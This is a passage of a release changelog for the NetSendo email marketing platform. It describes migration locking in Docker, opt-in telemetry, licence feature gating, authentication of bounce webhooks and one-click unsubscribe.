- **Only one container migrates and seeds the database.** app, scheduler, queue and reverb run the same entrypoint and `docker compose up -d` starts them together, so on a fresh install and on every update that ships migrations all four ran the migrations and the seeders at once. The logs showed `SQLSTATE[42S01] Table 'users' already exists`, "148 migration(s) still pending after 3 attempts" and seeding that failed with `Table 'names' doesn't exist`; the database ended up complete only because another container finished the work, and since MySQL cannot roll back DDL a migration could be left half-applied. `docker/php/docker-entrypoint.sh` now runs the migrations, the seeding and the startup upkeep (default automations, lead scoring rules, stale queue jobs) under a MySQL named lock (`GET_LOCK`) that one container holds while it prepares the database; the others wait and start when it is done. The lock lives on the database server, so it works with any `docker-compose.yml` and whether or not the containers share a volume, and MySQL drops it when its holder disconnects: a container that dies cannot leave it behind.
- `docker-compose.yml` and `docker-compose.dev.yml` set `NETSENDO_RUN_MIGRATIONS=false` for scheduler, queue and reverb: they leave migrating and seeding to the app and wait until the schema is up to date. Without the variable (a compose file from before this change) the containers take the lock in turn: the first one migrates and seeds, the others find nothing left to do. `NETSENDO_MIGRATIONS_WAIT_TIMEOUT` (seconds, default 1800) caps the wait; after it a container starts without preparing the database.
- **`php artisan migrate` and `php artisan db:seed` wait for each other, with any entrypoint.** `docker-compose.yml` mounts the installation's own copy of `./docker/php/docker-entrypoint.sh` over the one in the image, so `docker compose pull` alone does not bring the new entrypoint. The image therefore also guards the two commands themselves (`App\Console\MigrationLock`, a second MySQL named lock taken on a connection of its own when either command starts and released when it ends): with an older entrypoint the four containers still each start `migrate`, but one migrates while the others wait and then find nothing to migrate, and the seeders run one after another instead of into half-created tables. This also covers *Run migrations* in the admin panel. The wait is capped by the same `NETSENDO_MIGRATIONS_WAIT_TIMEOUT` (the command then fails rather than starting a second migration); other database drivers, and errors while taking the lock, leave the commands as they were.
- To get the full fix (only the app migrates and seeds, the other containers start once it is done), update `docker/php/docker-entrypoint.sh` and `docker-compose.yml` as well: `git pull`, or download both from this release.
- Checked in Docker with the 2.6.0 image: a clean install with `install.sh` (252 migrations in one batch, starter templates, system messages and names seeded once) and an update with a pending, deliberately slow migration, with the new and with the old `docker-compose.yml`: the migration ran once, in one container, with no "already exists" error, while the others waited. The previous entrypoint in the same update ran it in all four containers and failed in three with `Table ... already exists`. With the previous entrypoint and compose file and the guarded commands, a clean install ran all 253 migrations in one container in one batch while the other three waited, with no error, and seeded templates, system messages and names without duplicates; the new entrypoint and the guarded commands together do not block each other. `tests/Feature/MigrationLockTest.php` covers waiting, giving up after the timeout, running without the lock on errors and on sqlite, nested commands, and that `migrate` started with `php artisan` or `Artisan::call()` reaches the lock.
- **The Delete key removed the whole selected block in the template builder while typing.** The builder's keyboard shortcut deleted the selected block on every press of Delete anywhere on the page, so forward delete (Delete on Windows and Linux, fn+Delete on a Mac) in a block's text, a button label, a URL, alt text or the AI prompt removed the block instead of one character, with no confirmation and no undo. Delete and Escape are now ignored while the cursor is in a text field, a select or editable content, and while the AI assistant, the mobile panel or the insert or product picker is open; Delete also does nothing during preview, where the canvas is hidden. With the block selected on the canvas, Delete still removes it and Escape still deselects it and closes the preview; Ctrl/Cmd+S saves from anywhere as before (`Pages/Template/Builder.vue`).
- **Clicking into a text block's content field no longer strips its formatting** (email template builder). The field showed the block's text without its HTML tags and saved that text back every time it lost focus, so clicking into it and out again turned links, bold text, line breaks and paragraphs into one plain paragraph. It now saves only after you change the text, and it reloads after AI Generate, Improve or the AI assistant panel change the block, so old text can no longer overwrite the AI result. Editing keeps the formatting too: see the rich-text editor under *Changed*.

- **Release titles with build metadata.** *Settings → Updates* removes the version from a GitHub release name to show its title. The version went into a regular expression with only its dots escaped, so a version such as `2.4.1+build.7` was not recognised and the whole name showed as the title. All regular-expression characters are now escaped (CodeQL `js/incomplete-sanitization`).
- **HTML is turned into text with the browser's parser instead of a tag regex** (new `utils/htmlText.js`, `htmlToText()`), in two places that show or copy text: the text preview of blocks inside a columns block in the template builder, and *Copy* with *Plain text without formatting* in the message AI assistant. Entities are now decoded (`Tom &amp; Jerry` shows and copies as `Tom & Jerry`, not with the entity) and `<script>`/`<style>` content is left out. Neither place puts the result into HTML, so this was not exploitable (CodeQL `js/incomplete-multi-character-sanitization`).

### Documentation

- README, CONTRIBUTING and DOCKER_INSTALL match the current stack: Laravel 13, Inertia 3, MySQL 8.4 LTS, Node.js 24, the real ports of both stacks, `CACHE_STORE` instead of `CACHE_DRIVER`, AI keys set in *Settings → AI Integrations* instead of `.env`, the licence activation as the licence page does it, and version examples for 2.6.0. The links to `docs.netsendo.com`, `forum.netsendo.com`, `support.netsendo.com` and `netsendo.com/courses` (none of them exists) point to the documentation and guides on netsendo.com, GitHub Issues and the official Telegram channel. README has a short privacy section (no third-party assets in the panel, telemetry off by default, what the licence check sends).
- DOCKER_INSTALL no longer appends a second `APP_KEY` line to `.env`: with the empty `APP_KEY=` line left in place the entrypoint tried to write a key into the read-only file and stopped. The key now replaces that line.
- SECURITY.md lists 2.6.x as the supported version; CONTRIBUTING shows how to run the tests and no longer claims that CHANGELOG lists every contributor.

## [2.6.0] – Opt-in, anonymous telemetry - 2026-11-08

**Release date:** 2026-11-08

### Added

- **Opt-in, anonymous usage report — off by default.** An installation can send NetSendo PSA one report a day with its version, plan, kind of deployment and which features are in use, so we know which versions are still running and what to fix and build first. **Nothing is sent until the administrator switches it on** under *Settings → Telemetry* (new, administrator only), and it can be switched off at any time. 2.5.1 removed the hard-coded Google Analytics; this is its consented, documented replacement and sends nothing to Google or any other third party.
  - **What is sent** (`POST https://netsendo.com/api/telemetry`, JSON): a random installation id created when telemetry is switched on (not derived from the domain, licence key, email or any account), the NetSendo version, plan (`silver`/`gold`/`none`), deployment (`docker`/`cloud`/`other`), panel language, PHP, database and queue driver versions; counts **as ranges only** (`0`, `1-10`, `11-100`, `101-1k`, `1k-10k`, `10k-100k`, `100k-1m`, `1m+`) of contacts, lists, users, campaigns and emails/SMS sent in the last 30 days, active funnels and automations, webinars, forms and mailboxes; true/false flags for SMS, AI, Brain, MCP, API keys, webhooks, CRM, webinars, A/B tests and the WooCommerce, WordPress, n8n, Shopify, Stripe, Polar, Calendly, Google Calendar and Zoom integrations; and provider *types* (e.g. `smtp`, `twilio`, `openai`). **Never sent:** contacts or their data, email addresses, names, subjects or content of messages, list/form/campaign names, the domain, host names, keys, logs. Every field is listed in [`docs/TELEMETRY.md`](docs/TELEMETRY.md) and at <https://netsendo.com/en/docs/telemetry>; netsendo.com stores only those fields and no IP address.
  - **See before you agree:** the settings page shows the exact report generated from the installation, the installation id and when the last report was sent. `php artisan netsendo:telemetry --show` prints it on the command line.
  - **Switching off** stops the reports and asks netsendo.com to delete every report of that installation id (`DELETE /api/telemetry/{id}`); a later opt-in gets a new id.
  - **Asked once:** the dashboard shows the administrator a short question (*Turn on* / *See what is sent* / *No, thanks*); either answer is kept and the question does not come back.
  - **Environment:** `NETSENDO_TELEMETRY=true|false` overrides the panel and locks the switch (unset: the panel decides, default off). `NETSENDO_DEPLOYMENT=docker|cloud|other` sets the reported deployment (unset: `docker` when `/.dockerenv` exists, else `other`); NetSendo Cloud sets `cloud`. `NETSENDO_TELEMETRY_URL` changes the endpoint.
  - **Schedule:** `netsendo:telemetry` runs hourly (minute 17) and sends once a day in an hour derived from the installation id, or at once when the last report is more than two days old. A failed send is logged and never affects the installation. Sleeping (dormant) Cloud instances send nothing, like every other scheduled job.
  - Code: `app/Services/Telemetry/{TelemetryService,TelemetryReport,TelemetryClient}.php`, `app/Console/Commands/SendTelemetry.php`, `TelemetrySettingsController`, `Pages/Settings/Telemetry/Index.vue`, `Components/Dashboard/TelemetryNotice.vue`; texts in en, pl, de, es. Covered by `tests/Feature/TelemetryTest.php` (off by default, only documented fields and nothing identifying, ranges, sending and deletion, administrator only, environment override, asked once).

## [2.5.2] – The panel and webinar pages load nothing from other hosts - 2026-11-07

**Release date:** 2026-11-07

### Changed

- **The panel loads its logos, favicon and fonts from your installation.** Until now every page of the panel, its sign-in page and the affiliate partner portal fetched the NetSendo logos and favicon from `gregciupek.com` and the Figtree and Inter fonts from `fonts.bunny.net`, so each page view gave those hosts the IP address and browser of the person using it. The images now ship in `public/images/brand` (the n8n logo in `public/images/integrations`), the fonts are bundled by Vite from the `@fontsource/figtree` and `@fontsource/inter` packages (SIL Open Font License), and the share image (`og:image`, `twitter:image`) points at your installation. The panel looks the same.
- **Public webinar pages no longer load the Tailwind Play CDN.** The registration, post-registration, thank-you, watch and replay pages fetched `cdn.tailwindcss.com` on every visit: a request to another host from your subscribers' browsers, made with a script Tailwind does not support in production. They now use a stylesheet built with the app (`resources/css/webinar.css`, about 6 KB gzipped) and look the same. The watch and replay pages also stop loading the panel's JavaScript bundle, which they did not use (it only threw an error in the browser console there).
- What a webinar's owner adds still loads from where they chose: YouTube, Vimeo and Calendly embeds, and a Google Font picked in the page builder.
- `tests/Feature/NoThirdPartyAssetsTest.php` checks that the sign-in page, the panel and the five webinar pages load scripts, styles, icons and images only from the installation, that the former hosts are gone from the frontend sources, and that every `@vite()` entry a view asks for is built.

### Fixed

- The countdown, "not started yet" and "session ended" screens of the webinar watch page show their gradient again (gray, indigo, purple) instead of fading to black at the edges. The panel stylesheet and the Tailwind CDN, both loaded there, cancelled each other's gradient colours.

## [2.5.1] – Installations no longer contact Google Analytics - 2026-11-07

**Release date:** 2026-11-07

### Removed

- **NetSendo no longer sends page views from your installation to Google Analytics.** Until now every installation, self-hosted and NetSendo Cloud alike, loaded Google's `gtag.js` with NetSendo's own measurement ID `G-96J7WQ3SMT` on every page rendered by `app.blade.php`: the panel, its sign-in page and the affiliate partner portal (`/portal/...`). Each page view (its address, such as `/messages/36/stats`, the page title, and the browser and IP address of the person using it) went to Google and to NetSendo's analytics, without a consent banner and without the installation's operator being told. The partial `resources/views/partials/google-analytics.blade.php` and its include are removed. The panel and the partner portal now load no analytics or tracking script, from NetSendo or anyone else.
- Installations on 2.5.0 or earlier keep sending these page views until they are updated, so update. Nothing has to be configured. The tracking you set up yourself is not affected: open and click tracking, the NetSendo pixel and Live Visitors send their data only to your own installation.
- `tests/Feature/NoThirdPartyAnalyticsTest.php` checks that the sign-in page and the panel load no Google Analytics or Google Tag Manager script.

## [2.5.0] – The SILVER/GOLD split is complete - 2026-11-07

**Release date:** 2026-11-07

### Changed

- **The SILVER/GOLD split is complete.** Besides the features enforced since 2.4.0, these now need an active GOLD licence (refused on the server, in the panel, the public API and MCP; 402 with `code: gold_required` for API calls):
  - **NetSendo Brain autonomy** (`brain_autonomy`): the semi-automatic and autonomous modes, the autonomous cron (`brain:run-cron` is skipped), goals, the weekly digest, the Telegram bot, web research (Perplexity, SerpAPI) and voice input. **The Brain chat in manual mode stays in SILVER.** Without GOLD `AiBrainSettings::work_mode` and `getAgentMode()` read `manual` whatever is stored (the stored choice applies again with GOLD), goals are not detected in chat, research reports itself unavailable, the prompt no longer mentions the cron or Telegram, and the Telegram webhook answers 200 with a short GOLD notice without running anything.
  - **AI Campaign Auditor** (`campaign_auditor`): running audits, applying and measuring recommendations, advisor settings, the daily `audit:run --all`, and the AI analysis in campaign statistics. Past audits and the statistics stay readable.
  - **Deliverability Shield** (`deliverability_shield`): adding and checking domains, alerts, DNS record generators, InboxPassport (also the "Check Deliverability" button in the message editor) and the scheduled DNS checks and DMARC upgrades. Its dashboard shows the offer; domains and simulations stay readable and removable.
  - **NetSendo Mail Infrastructure** (`mail_infrastructure`): adding pools and IPs, provisioning, warming, DKIM, blacklist checks and their scheduled jobs. Sending through an NMI set up earlier keeps working.
  - **Segmentation dashboard** (`segmentation_dashboard`, AutoTag Pro). Audience filters in campaigns stay in SILVER.
  - **Split A/B steps in funnels** (`funnel_ab_split`): adding one in the builder, over the API or from a template, and copying a funnel that has one. Funnels stay in SILVER, and split steps a funnel already has can be kept and edited.
  - **Team members** (`unlimited_team_members`): SILVER has room for one team member besides the owner (a pending invitation counts); GOLD has no limit. Existing members keep their access.
- **One list of what each plan includes:** `config/netsendo.php` `plans` now holds the SILVER and GOLD sections, and the Licence page builds its plan cards from it (new `license.plan_features.*` and `license.plan_sections.*` texts in en, pl, de, es). It used to list the public API, funnels and team members as GOLD, which contradicted netsendo.com. A test checks that every `App\Licensing\Feature` is listed under GOLD and none under SILVER. The unused plan lists in `lang/*/license.php` are removed.
- **Sidebar:** Deliverability Shield, NMI, the segmentation dashboard and Campaign Auditor carry a GOLD badge, with a padlock while the licence lacks them (the static "PRO" and "AI" badges are gone).
- **README** describes the plans as enforced, and no longer claims NetSendo needs a licence to run.

### Fixed

- **Campaign Architect's plan comparison** named GPT-4, Claude and Gemini as GOLD; they work on SILVER. It now names OpenRouter and Ollama.

## [2.4.0] – GOLD features require the GOLD licence - 2026-11-07

**Release date:** 2026-11-07

### Changed

- **The GOLD plan sold on netsendo.com is now enforced in the application.** Until now only the Campaign Architect limit (3 plans on SILVER) was checked; A/B tests, auto and hybrid webinars and OpenRouter/Ollama worked on every installation, even without a licence. Without an active GOLD licence (no key, SILVER, or GOLD past its expiry) these are now refused on the server, in the panel, the public API, MCP and NetSendo Brain alike:
  - **A/B tests:** creating, editing, adding variants, starting and resuming (`ab-tests.*`, `POST/PUT /api/v1/ab-tests`, `.../variants`, `.../start`), a message saved with an A/B test (editor and `POST/PUT /api/v1/messages` with `ab_test_config`, refused before anything is saved), and Brain's `create_ab_test` / `start_ab_test` steps. When a message with a draft test starts sending without GOLD, the test is cancelled and the message goes out as written (`AbTestService::cancelDraftWithoutLicence`).
  - **Auto and hybrid webinars:** creating and copying them, saving the auto-webinar schedule and chat (`webinars.auto.schedule|import-chat|generate-chat|convert`), and adding, editing or generating chat scripts in the scenario builder. Without GOLD such a webinar takes no new registrations (`Webinar::canRegister()`).
  - **OpenRouter and Ollama:** adding them in AI settings, and every call through them (`AiService::getProvider`). Wherever the app picks an integration (default integration, AI model list, Brain's preferred and per-task model, Campaign Auditor, CardIntel, template AI) it now uses `AiIntegration::usable()`, which leaves them out without GOLD, so AI falls back to OpenAI, Anthropic, Gemini or Grok.
- **What keeps working after a GOLD licence ends** (EULA §5.5, nothing is deleted): tests that are already running finish and send the winner; results, pausing, picking the winner and deleting tests stay available; people already registered for an auto-webinar still get their session; auto-webinar settings stay readable; a message whose test already ran can still be edited; an existing OpenRouter/Ollama integration can be edited or removed.

### Added

- **One place for GOLD checks:** `App\Licensing\Feature` lists the GOLD features (`unlimited_ai_campaigns`, `advanced_ai`, `ab_tests`, `auto_webinars`, `hybrid_webinars`); `LicenseService::allows()`, `ensureAllows()` and `features()` check them, and the route middleware `licensed:<feature>` guards routes. A refused feature throws `App\Licensing\FeatureRequiresGold`: the public API and JSON calls get **402 Payment Required** with `code: gold_required`, `feature`, `required_plan` and `upgrade_url` (MCP shows its `message`), Inertia visits go back with a `gold_required` error and flash.
- **GOLD in the interface:** every page gets `license.features` (shared Inertia prop). New `useLicense()` composable (`can('ab_tests')`, `requireGold()`), `GoldBadge`, `GoldNotice` and an upgrade dialog (`Components/License/UpgradeModal.vue`, mounted in the main layout) that opens on a refused feature, including axios calls answered with 402. Locked controls and notices in the message editor's A/B panel, the webinar type choice, the auto-webinar configuration and scenario builder pages, and the OpenRouter/Ollama cards in AI settings. Texts in en, pl, de, es.
- `tests/Feature/GoldFeatureGatingTest.php` (24 tests) covers SILVER, GOLD and expired GOLD for each feature.

### Fixed

- **Campaign Architect limit messages showed raw text:** the limit dialog printed `:limit` literally and the plan counter showed the key `campaign_architect.campaigns_label`; the 403 answer returned the key `campaign_architect.campaign_limit_reached`. All three are translated now (en, pl, de, es).
- **The default AI integration could pick an inactive Ollama integration** (`AiService::getDefaultIntegration` combined `orWhere('provider', 'ollama')` without grouping).
- The licence plan is read in one database query instead of four per check (`LicenseService`).

## [2.3.2] – Welcome email for NetSendo Cloud, sign-up shown only when possible - 2026-11-07

**Release date:** 2026-11-07

### Changed

- **A new NetSendo Cloud instance welcomes its administrator instead of sending a "password reset":** `netsendo:bootstrap` tells the password relay that the email is a welcome (`reason: welcome`) and in which language (`--locale`, the language of the order). Before, the first email a Cloud customer got read "We received a request to reset the password", in English.
- **The password relay gets this installation's sign-in address** (`login_url`, from `APP_URL`) with every request, plus the language and the administrator's name. The relay builds the link in the email from it, so "Forgot password" emails link to your own NetSendo. Before, the link could point to the relay's own host.

### Fixed

- **The sign-in page offers registration only while it is possible:** "Don't have an account? Sign up" shows only before the first account exists. Registration creates the administrator. After that (on a self-hosted installation after the first sign-up, on a Cloud instance right after installation) it is closed, and the administrator adds further users. Self-hosted installations work as before: the first person to open a fresh installation registers as its administrator.
- **"Registration is closed" is translated** (en, pl, de, es; it was Polish only) and says why: the installation already has an administrator. Covered by `tests/Feature/RegistrationClosedTest.php` and `tests/Feature/BootstrapCommandTest.php`.

## [2.3.1] – NetSendo Cloud gets new versions right away - 2026-11-07

**Release date:** 2026-11-07

### Changed

- **New versions reach NetSendo Cloud right after the release:** once the Docker image of a version (`vX.Y.Z`) is published, `.github/workflows/docker-publish.yml` tells Aderlo, which hosts NetSendo Cloud, through a signed call to its catalog. Before, hosted instances waited for the hosting provider's nightly registry check. The instances are updated one group at a time, at night. A release whose notes have a `### Security` section is installed at once, so use that section only for vulnerability fixes. The key (`ADERLO_RELEASE_KEY`) can only refresh the catalog. Self-hosted installations are not affected.

## [2.3.0] – Buy GOLD in the app, sleeping Cloud instances - 2026-11-07

**Release date:** 2026-11-07

### Added

- **Sleeping mode for hosted (Cloud) instances** (`NETSENDO_DORMANT=true`, config `netsendo.dormant`). When a NetSendo Cloud subscription ends, the hosting provider puts the instance to sleep instead of deleting it; the owner can resume it with all data. While asleep (`App\Http\Middleware\DormantMode`):
  - Unsubscribe links in messages sent before keep working. A GET of a list link shows a confirmation page that POSTs the same signed URL as an RFC 8058 one-click request, because the usual confirmation email cannot be sent. One-click POSTs, the confirmation links and the account-wide unsubscribe work as before.
  - Nothing is sent: the unsubscribe fires no automations, webhooks or emails (`SubscriberUnsubscribed` listeners are dropped), mail goes to the `array` mailer, queued jobs are discarded, scheduled tasks are skipped and a running queue worker pauses.
  - Every other page, sign-in and the API answer 503 with an "instance asleep" page (JSON `{"error":"instance_asleep"}` for the API), `noindex`, in en, pl, de and es. `/up` still answers.
  - Covered by `tests/Feature/DormantModeTest.php`.
- **`php artisan netsendo:bootstrap`** sets up a hosted installation without the first-run screen, so the first visitor can no longer register the administrator: `--admin-email` (required), `--admin-name`, `--locale`, `--license` (verified with the licence server for the host of `APP_URL` or `--domain`) and `--no-password-mail`. The administrator gets a password by email through the same relay as "Forgot password" (now `App\Services\PasswordRelayService`). Safe to run again; refuses an installation that already has users. Covered by `tests/Feature/BootstrapCommandTest.php`.
- **Buy GOLD from the licence page.** The "Upgrade to GOLD", plan card and "Renew GOLD" buttons (until now "coming soon") open the NetSendo store at netsendo.com with the installation's domain and admin email filled in. After payment GOLD switches on in the installation by itself, without copying the key:
  - `POST /license/buy-gold` creates a random secret, stores it encrypted (setting `license_claim_secret`) and returns the store URL with `claim` = SHA-256 of the secret. Only the hash passes through the browser.
  - `POST /license/claim-gold` sends the secret to the store (`POST {store}/api/billing/claim`, server to server), gets the key, verifies it with the licence server and activates it. The licence page polls it while the customer pays; the new command `license:claim-gold` (every 5 minutes) finishes purchases when the page was closed. A purchase is waited for 72 hours.
  - New config `netsendo.store_url` (`NETSENDO_STORE_URL`, default `https://netsendo.com`; empty hides the purchase) replaces `stripe_gold_payment_link`.
  - Translations: en, pl, de, es. Covered by `tests/Feature/GoldPurchaseTest.php`.

### Security

- **The licence activation webhook stores only confirmed keys:** `POST /api/license/webhook` was public and saved any key and plan it received, so anyone could switch an instance to GOLD. It now stores a key only after the licence server confirms it, and takes the plan and expiry from that answer.

- **Bounce webhooks are authenticated:** `/webhooks/bounce/{sendgrid,postmark,mailgun,generic}` were public and checked no signature, token or source. Anyone who knew an instance URL could POST a fake bounce and mark any subscriber address as bounced. Each mailbox now has its own URL, `/webhooks/bounce/{provider}/{mailbox}`, and every request is checked with the provider's own mechanism:
  - **SendGrid:** Signed Event Webhook. The ECDSA signature of the timestamp and the raw body (`X-Twilio-Email-Event-Webhook-Signature` / `-Timestamp`) is verified with the account's verification key.
  - **Mailgun:** HMAC-SHA256 of the timestamp and the token with the HTTP webhook signing key (the `signature` object), compared with `hash_equals`.
  - **Postmark** (Postmark does not sign) and **generic:** a per-mailbox NetSendo token, sent as the Basic auth password, the `X-NetSendo-Webhook-Token` header, a Bearer token or `?token=`, compared with `hash_equals`.
  - SendGrid and Mailgun requests are accepted only within 5 minutes of their timestamp (`BOUNCE_WEBHOOK_TIMESTAMP_TOLERANCE`), and each signature only once, so a captured request cannot be replayed. This matters most for Mailgun, which does not sign the event body.
  - Requests without valid credentials get 401 and are logged as `Bounce webhook rejected` with the provider, the mailbox, the reason and the IP address. This covers an unknown mailbox and a mailbox with no secret set.
  - **The old URLs without a mailbox are rejected (401).** Installs that set one up at a provider must copy the new URL and the secret from the mailbox. The panel never showed the old URLs and no documentation described them.
  - A webhook now only changes the subscribers of the mailbox's owner. `BounceProcessingService::processBounce()` gained an optional `$userId`. Before, it picked the first subscriber with the address in any account of the instance.
  - Secrets are set in **Settings → Mailboxes → edit → Bounce webhooks**, with a tab per provider, the URL to copy, the SendGrid and Mailgun key fields, and token generation for Postmark and generic webhooks. They are stored encrypted in the new column `mailboxes.bounce_webhook_credentials` (migration `2026_11_07_120000`), and the Mailgun key is never sent back to the browser. The new route `POST /settings/mailboxes/{mailbox}/bounce-webhook-token` generates the token. Translations: en, pl, de, es.
  - Setup per provider is described in `docs/BOUNCE_WEBHOOKS.md`. Covered by `tests/Feature/BounceWebhookAuthenticationTest.php` (valid, invalid and missing credentials per provider, stale timestamps, replays, old URLs, account isolation) and `tests/Feature/MailboxBounceWebhookSettingsTest.php`.

### Fixed

- **A renewed GOLD no longer shows as expired:** the daily licence check (`license:verify`) now copies the plan and expiry from the licence server, so the monthly renewal moves the local expiry date too.
- **GOLD works only with a valid GOLD licence; everything else is SILVER:** `LicenseService::getCurrentPlan()` is now the one rule for GOLD and SILVER: GOLD only while a GOLD key is stored and its expiry has not passed. No licence, a GOLD plan without a key, or an expired GOLD works as SILVER (campaign limit, GOLD-only features). The shared `license.plan` prop (sidebar, dashboard, Campaign Architect), the `CheckInstallation` attribute and `/api/license/status` (`effective_plan`) use it. Before, they read the stored plan and ignored expiry, so GOLD stayed unlocked after it ended until the daily check removed it.
- **Deliverability showed GOLD features to nobody:** it checked `$user->license?->plan`, a relation the user model does not have. It now uses the installation's licence.
- **An ended GOLD falls back to SILVER:** when the licence server reports a GOLD licence inactive, the installation requests its free SILVER licence (with the licence email) instead of removing the licence, as EULA 5.5 describes. Without a licence email it uses the account owner's email; if no SILVER key comes back the licence is removed and the app works as SILVER.

- **The bounce mailbox and custom headers sections of the mailbox form showed translation keys** (`mailboxes.bounce.section_title`, `mailboxes.custom_headers.add` …) instead of text. The keys existed only in the PHP language files, so they are now in the panel's locale files too (en, pl, de, es).
- **Bounces from the bounce mailbox (IMAP) and from SMTP errors could hit another account's subscriber:** both looked the address up across all accounts of the instance and took the first match. They now only touch the account that sent the mail: the mailbox owner for IMAP, and the subscriber's own account for SMTP errors. Covered by `tests/Feature/BounceOwnerScopeTest.php`.
- **Abandoned-cart automations never ran on their own:** `pixel:detect-abandoned-carts` feeds the `pixel_cart_abandoned` trigger but was not in the scheduler, so it ran only when started by hand. It now runs every 15 minutes (`routes/console.php`, log `storage/logs/pixel-abandoned-carts.log`). Two fixes come with it:
  - A cart triggers once. The old check allowed a new trigger after 24 hours, so the same unpurchased cart re-triggered every day for up to 7 days. It also blocked a genuinely new cart for 24 hours after a trigger. A new `add_to_cart` or `checkout_started` event now starts a new cart.
  - The new `--max-age` option (default 48 hours) skips carts whose last cart activity is older. Without it, the first scheduled run would have triggered automations for carts up to a week old.
  - Covered by `tests/Feature/AbandonedCartDetectionTest.php`.
- **Redis could evict queued jobs:** `docker-compose.yml` ran Redis with `--maxmemory-policy allkeys-lru`, and queues, cache and sessions share that instance. When Redis reached 256 MB, it could drop waiting jobs (emails, automations) without any error. The policy is now `volatile-lru`, which evicts only keys with an expiry: cache entries and sessions, never queued jobs. If memory is full and only keys without an expiry are left (a very large backlog), Redis rejects new writes with an OOM error instead of losing jobs. In that case raise `--maxmemory`.
  - `install.sh` downloads the new `docker-compose.yml`, so new installs get the change.
  - Existing installs keep their copy of the file. To apply the change there, edit the `command:` line of the `redis` service and run `docker compose up -d redis`. Alternatively, apply it without a restart with `docker compose exec redis redis-cli CONFIG SET maxmemory-policy volatile-lru`, then also edit the file so the setting survives a restart.

### Changed

- **n8n node 1.3.3 is the latest in the plugin registry** (`netsendo.plugins.n8n.version`), so n8n instances still on 1.3.2 are told to update. The NetSendo Trigger in 1.3.2 rejected genuine webhook deliveries whose payload held a URL or non-ASCII text (e.g. Polish names): it re-encoded the parsed JSON before checking the `X-NetSendo-Signature` HMAC, while NetSendo signs the exact `json_encode()` bytes it sends. 1.3.3 checks the raw body in constant time.

## [2.2.1] – Message editor 502 fix - 2026-11-07

**Release date:** 2026-11-07

### Fixed

- **Opening the email editor directly answered 502 Bad Gateway:** a full page load (a link, a refresh, a bookmark) of `/messages/create` or `/messages/{id}/edit` failed, while getting there by clicking inside the panel worked. Laravel's `AddLinkHeadersForPreloadedAssets` middleware put every JavaScript and CSS chunk of the page into one `Link` response header; the editor has about 27 of them, and with the absolute asset URLs and the cookies the response headers grew past nginx's default 4 KB FastCGI buffer, so nginx dropped the response. The header now lists at most 8 assets (`AddLinkHeadersForPreloadedAssets::using(8)` in `bootstrap/app.php`), which keeps every page's headers at about 2 KB. Nothing loads later than before: the page HTML still carries a `<link rel="modulepreload">` for every chunk. The fix ships in the image, so existing installs need no change of their nginx configuration.
- **`docker/nginx/default.conf` gives PHP responses larger header buffers** (`fastcgi_buffer_size 32k`, `fastcgi_buffers 16 16k`), so new installs have headroom if headers grow again. Existing installs keep their copy of this file until they replace it.

## [2.2.0] – Security updates, Laravel 13, Inertia 3, MySQL 8.4 - 2026-11-06

**Release date:** 2026-11-06

### Added

- **Every e-mail has a text/plain part:** SendGrid sent `text/html` only and SMTP, Gmail and NMI only `->html()`, so all mail went out HTML-only — scored down by spam filters (SpamAssassin `MIME_HTML_ONLY`) and unreadable in text-only clients. Mail is now `multipart/alternative`: SendGrid gets `text/plain` before `text/html` (the order its API requires), the Symfony-based providers get `->text()`.
  - **A message's own plain text** — new column `messages.plain_text`, in the editor below the content (*Plain-text version*), and in the API: `plain_text` on `POST|PUT /api/v1/messages` (and `/campaigns`), `POST /api/v1/email/send` and `POST /api/v1/email/batch`; `null` clears it. Placeholders are filled as in the content.
  - **Otherwise generated from the HTML** by the new `App\Helpers\EmailPlainText`: paragraphs, line breaks, list items, headings, image alt texts and links as `label (https://…)`; `<head>`, styles, scripts, comments, elements hidden with `display:none` (the preheader), invisible padding characters and 1×1 pixels are dropped. SendEmailJob generates it before links are rewritten for tracking, so the text carries the real link targets. A translation with its own content gets text generated from that content, not the original plain text. System emails, test sends and webinar emails get generated text too.
  - `EMAIL_PLAIN_TEXT_ALTERNATIVE=false` (`netsendo.email.plain_text_alternative`) sends HTML only, as before. `MailProviderInterface::send()` gained two optional parameters, `?string $textContent` and `?bool $trackingEnabled`; a custom provider implementing the interface must add them. Covered by `tests/Feature/PlainTextAlternativeTest.php`.
- **RFC 8058 one-click unsubscribe — list mail can be left in one click, as Gmail and Yahoo require from bulk senders:** the unsubscribe URLs (`/unsubscribe/{subscriber}/{list}`, `/unsubscribe/{subscriber}`) answered GET only (POST: 405), and a GET is two-step — it emails an *unsubscribe_request* first. Panel defaults even suggested `List-Unsubscribe-Post: List-Unsubscribe=One-Click` for a URL that could not take it.
  - **The same signed URLs now take a POST** (`UnsubscribeController::oneClick()` / `globalOneClick()`, routes `subscriber.unsubscribe.one-click` and `subscriber.unsubscribe.global.one-click`, exempt from CSRF as `unsubscribe/*`). With the body `List-Unsubscribe=One-Click` it unsubscribes at once — through `Subscriber::unsubscribeFromList()`, so what is still planned for the list is dropped and `SubscriberUnsubscribed` fires (source `one_click`, `one_click_global`) for automations, webhooks and the *unsubscribed_confirmation* email. Without that body it answers 400 and changes nothing; an invalid signature answers 403; a repeated POST changes nothing. GET is unchanged.
  - **Broadcasts and autoresponders with at least one list get the headers automatically:** `List-Unsubscribe: <signed URL>` and `List-Unsubscribe-Post: List-Unsubscribe=One-Click`. The URL is the list's — the message's only list, or of a message to several lists the one the subscriber is an active member of — else the account-wide URL, whose POST leaves every list. A single `POST /api/v1/email/send` without a list may be transactional and gets them only with its own `headers`.
  - **A configured `List-Unsubscribe` wins** (account defaults, list, mailbox, message `headers`, in that order); it gets `List-Unsubscribe-Post` added only when it carries NetSendo's own URL (`[[unsubscribe_url]]`), not a foreign one. In headers `[[unsubscribe_url]]`, `[[unsubscribe_link]]` and `[[unsubscribe]]` are now the URL above — for a message to several lists that was the preferences page, which cannot take a one-click POST. `EMAIL_LIST_UNSUBSCRIBE=false` (`netsendo.email.list_unsubscribe`) switches the automatic headers off. Covered by `tests/Feature/OneClickUnsubscribeTest.php`.
